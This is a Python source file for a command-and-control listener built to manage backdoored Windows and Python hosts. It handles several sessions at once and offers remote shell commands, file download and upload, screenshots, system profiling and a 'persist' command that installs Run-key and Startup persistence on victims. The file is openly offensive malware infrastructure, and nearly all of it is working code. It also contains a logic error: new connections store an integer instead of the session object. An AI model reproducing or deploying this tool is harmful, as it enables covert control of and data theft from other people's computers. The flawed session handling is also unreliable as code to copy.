#!/usr/bin/env python3
"""
C2 Listener for Python/PowerShell Backdoors
Multi-client handler with interactive shell, file transfer, and session management.
"""

import socket
import threading
import json
import base64
import sys
import os
import readline
import atexit
from pathlib import Path
from typing import Dict, Optional, List
from datetime import datetime
import signal


class Session:
    def __init__(self, sess_id: int, conn: socket.socket, addr: tuple, info: dict):
        self.id = sess_id
        self.conn = conn
        self.addr = addr
        self.info = info
        self.cwd = info.get("cwd", "?")
        self.alive = True
        self.created = datetime.now()
        self.last_seen = datetime.now()
        self._buffer = b""
    
    def send(self, data: dict):
        payload = json.dumps(data).encode() + b"\n"
        self.conn.sendall(payload)
    
    def recv(self) -> Optional[dict]:
        try:
            while b"\n" not in self._buffer:
                chunk = self.conn.recv(8192)
                if not chunk:
                    return None
                self._buffer += chunk
            line, self._buffer = self._buffer.split(b"\n", 1)
            self.last_seen = datetime.now()
            return json.loads(line.decode())
        except (ConnectionResetError, ConnectionAbortedError, json.JSONDecodeError):
            return None
        except Exception:
            return None
    
    def close(self):
        self.alive = False
        try:
            self.conn.close()
        except:
            pass


class C2Listener:
    def __init__(self, host: str = "0.0.0.0", port: int = 4444):
        self.host = host
        self.port = port
        self.server: Optional[socket.socket] = None
        self.sessions: Dict[int, Session] = {}
        self.next_id = 1
        self.current: Optional[Session] = None
        self.running = False
        self.history_file = Path.home() / ".c2_history"
        self._load_history()
        atexit.register(self._save_history)
    
    def _load_history(self):
        try:
            readline.read_history_file(str(self.history_file))
        except:
            pass
    
    def _save_history(self):
        try:
            readline.write_history_file(str(self.history_file))
        except:
            pass
    
    def start(self):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.bind((self.host, self.port))
        self.server.listen(50)
        self.running = True
        
        print(f"[*] Listening on {self.host}:{self.port}")
        print("[*] Type 'help' for commands\n")
        
        accept_thread = threading.Thread(target=self._accept_loop, daemon=True)
        accept_thread.start()
        
        self._command_loop()
    
    def _accept_loop(self):
        while self.running:
            try:
                conn, addr = self.server.accept()
                conn.settimeout(5)
                init = self._recv_init(conn)
                if init and init.get("type") == "init":
                    sess = Session(self.next_id, conn, addr, init)
                    self.sessions[self.next_id] = self.next_id
                    self.next_id += 1
                    print(f"\n[+] Session {sess.id} connected from {addr[0]}:{addr[1]} (PID: {init.get('pid')})")
                    print(f"    CWD: {sess.cwd}")
                    self._print_prompt()
                else:
                    conn.close()
            except Exception:
                if self.running:
                    pass
    
    def _recv_init(self, conn: socket.socket) -> Optional[dict]:
        buffer = b""
        try:
            while b"\n" not in buffer:
                chunk = conn.recv(4096)
                if not chunk:
                    return None
                buffer += chunk
            return json.loads(buffer.decode().strip())
        except:
            return None
    
    def _command_loop(self):
        while self.running:
            try:
                cmd = input(self._get_prompt()).strip()
                if not cmd:
                    continue
                self._handle_command(cmd)
            except (KeyboardInterrupt, EOFError):
                print()
                if self.current:
                    self._detach_session()
                else:
                    self._shutdown()
            except Exception as e:
                print(f"[!] Error: {e}")
    
    def _get_prompt(self) -> str:
        if self.current:
            return f"c2:{self.current.id}({self.current.addr[0]})> "
        return "c2> "
    
    def _print_prompt(self):
        sys.stdout.write(self._get_prompt())
        sys.stdout.flush()
    
    def _handle_command(self, cmd: str):
        parts = cmd.split(maxsplit=1)
        base = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""
        
        if base in ("help", "?"):
            self._print_help()
        elif base == "sessions":
            self._list_sessions()
        elif base == "use":
            self._use_session(arg)
        elif base == "background" or base == "bg":
            self._detach_session()
        elif base == "kill":
            self._kill_session(arg)
        elif base == "exit" or base == "quit":
            self._shutdown()
        elif base == "shell":
            self._send_to_current(arg)
        elif base == "download":
            self._handle_download(arg)
        elif base == "upload":
            self._handle_upload(arg)
        elif base == "screenshot":
            self._request_screenshot()
        elif base == "sysinfo":
            self._request_sysinfo()
        elif base == "persist":
            self._send_to_current("persist")
        elif base == "unpersist":
            self._send_to_current("unpersist")
        elif base == "clear":
            os.system("cls" if os.name == "nt" else "clear")
        else:
            print(f"[!] Unknown command: {base}. Type 'help' for commands.")
    
    def _print_help(self):
        help_text = """
[Session Management]
  sessions              List all active sessions
  use <id>              Switch to session <id>
  background / bg       Return to main prompt (keep session alive)
  kill <id>             Terminate session <id>
  exit / quit           Shutdown listener

[Remote Execution]
  shell <cmd>           Execute command on current session
  <cmd>                 Direct command (when in session)
  sysinfo               Get detailed system information
  screenshot            Capture screenshot (requires Pillow on target)

[File Operations]
  download <path>       Download file from target
  upload <local> <remote>  Upload local file to target

[Persistence]
  persist               Install persistence (Run key + Startup)
  unpersist             Remove persistence

[General]
  clear                 Clear screen
  help / ?              Show this help
"""
        print(help_text)
    
    def _list_sessions(self):
        if not self.sessions:
            print("[*] No active sessions")
            return
        
        print(f"{'ID':>4}  {'Address':<21}  {'PID':>8}  {'CWD':<40}  {'Alive'}")
        print("-" * 90)
        for sid, sess in sorted(self.sessions.items()):
            marker = "*" if sess is self.current else " "
            alive = "yes" if sess.alive else "no"
            cwd = sess.cwd[:38] + ".." if len(sess.cwd) > 40 else sess.cwd
            print(f"{marker}{sid:>3}  {sess.addr[0]}:{sess.addr[1]:<14}  {sess.info.get('pid', '?'):>8}  {cwd:<40}  {alive}")
    
    def _use_session(self, arg: str):
        try:
            sid = int(arg)
        except ValueError:
            print("[!] Invalid session ID")
            return
        
        if sid not in self.sessions:
            print(f"[!] Session {sid} not found")
            return
        
        self.current = self.sessions[sid]
        print(f"[*] Switched to session {sid} ({self.current.addr[0]})")
        print(f"[*] Type 'background' or 'bg' to return, 'exit' to quit listener")
    
    def _detach_session(self):
        if self.current:
            print(f"[*] Backgrounded session {self.current.id}")
            self.current = None
        else:
            print("[*] No active session")
    
    def _kill_session(self, arg: str):
        try:
            sid = int(arg)
        except ValueError:
            print("[!] Invalid session ID")
            return
        
        if sid not in self.sessions:
            print(f"[!] Session {sid} not found")
            return
        
        sess = self.sessions.pop(sid)
        sess.close()
        if sess is self.current:
            self.current = None
        print(f"[*] Killed session {sid}")
    
    def _send_to_current(self, cmd: str):
        if not self.current:
            print("[!] No active session. Use 'sessions' then 'use <id>'")
            return
        
        if not self.current.alive:
            print("[!] Session dead")
            self.current = None
            return
        
        self.current.send({"cmd": cmd})
        result = self.current.recv()
        
        if result is None:
            print("[!] Session lost")
            self.current.alive = False
            self.current = None
            return
        
        if "output" in result:
            print(result["output"])
        if "cwd" in result:
            self.current.cwd = result["cwd"]
        if result.get("exit"):
            print("[*] Session exited")
            self.current.alive = False
            self.current = None
        if "file" in result:
            self._save_file(result["file"])
    
    def _handle_download(self, arg: str):
        if not self.current:
            print("[!] No active session")
            return
        self._send_to_current(f"download {arg}")
    
    def _handle_upload(self, arg: str):
        if not self.current:
            print("[!] No active session")
            return
        
        parts = arg.split(maxsplit=1)
        if len(parts) != 2:
            print("[!] Usage: upload <local_path> <remote_path>")
            return
        
        local, remote = parts
        try:
            with open(local, "rb") as f:
                data = base64.b64encode(f.read()).decode()
            print(f"[*] Uploading {local} ({len(data)} bytes b64)...")
            self._send_to_current(f"upload {remote} {data}")
        except FileNotFoundError:
            print(f"[!] Local file not found: {local}")
        except Exception as e:
            print(f"[!] Upload error: {e}")
    
    def _request_screenshot(self):
        if not self.current:
            print("[!] No active session")
            return
        self._send_to_current("screenshot")
    
    def _request_sysinfo(self):
        if not self.current:
            print("[!] No active session")
            return
        self._send_to_current("sysinfo")
    
    def _save_file(self, file_info: dict):
        name = file_info["name"]
        data = base64.b64decode(file_info["data"])
        path = Path.cwd() / name
        i = 1
        while path.exists():
            stem = Path(name).stem
            suffix = Path(name).suffix
            path = Path.cwd() / f"{stem}_{i}{suffix}"
            i += 1
        path.write_bytes(data)
        print(f"[+] Saved {len(data)} bytes to {path}")
    
    def _shutdown(self):
        print("\n[*] Shutting down...")
        self.running = False
        for sess in self.sessions.values():
            sess.close()
        if self.server:
            self.server.close()
        sys.exit(0)


def main():
    import argparse
    parser = argparse.ArgumentParser(description="C2 Listener for Backdoors")
    parser.add_argument("-H", "--host", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("-p", "--port", type=int, default=4444, help="Bind port (default: 4444)")
    args = parser.parse_args()
    
    listener = C2Listener(args.host, args.port)
    listener.start()


if __name__ == "__main__":
    main()